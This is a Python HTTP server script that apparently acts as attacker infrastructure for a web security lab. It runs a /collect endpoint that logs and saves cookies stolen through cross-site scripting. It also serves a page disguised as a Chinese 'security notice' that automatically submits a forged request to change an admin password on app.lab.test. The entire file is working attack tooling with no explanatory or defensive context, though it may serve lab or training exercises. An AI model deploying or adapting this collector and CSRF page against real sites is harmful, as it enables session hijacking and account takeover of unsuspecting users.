#!/usr/bin/env python3
import urllib.parse
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from pathlib import Path


COLLECTED = Path("/tmp/web-xss-cookie")


class Handler(BaseHTTPRequestHandler):
    def do_GET(self):
        parsed = urllib.parse.urlparse(self.path)
        if parsed.path == "/health":
            self.reply(200, b"ok\n", "text/plain")
            return
        if parsed.path == "/collect":
            value = urllib.parse.parse_qs(parsed.query).get("c", [""])[0]
            value = urllib.parse.unquote(value)
            COLLECTED.write_text(value + "\n", encoding="utf-8")
            print(f"collected cookie: {value}", flush=True)
            self.reply(204, b"", "text/plain")
            return
        if parsed.path in ("/", "/csrf.html"):
            html = """<!doctype html><html><body>
<h1>安全公告</h1>
<form id="f" action="http://app.lab.test/admin/password.php" method="post">
<input name="password" value="csrfpwn"><button type="submit">继续</button></form>
<script>document.getElementById('f').submit();</script>
</body></html>""".encode("utf-8")
            self.reply(200, html, "text/html; charset=utf-8")
            return
        self.reply(404, b"not found\n", "text/plain")

    def reply(self, status, body, content_type):
        self.send_response(status)
        self.send_header("Content-Type", content_type)
        self.send_header("Content-Length", str(len(body)))
        self.end_headers()
        if body:
            self.wfile.write(body)

    def log_message(self, fmt, *args):
        print(fmt % args, flush=True)


if __name__ == "__main__":
    ThreadingHTTPServer(("0.0.0.0", 8000), Handler).serve_forever()
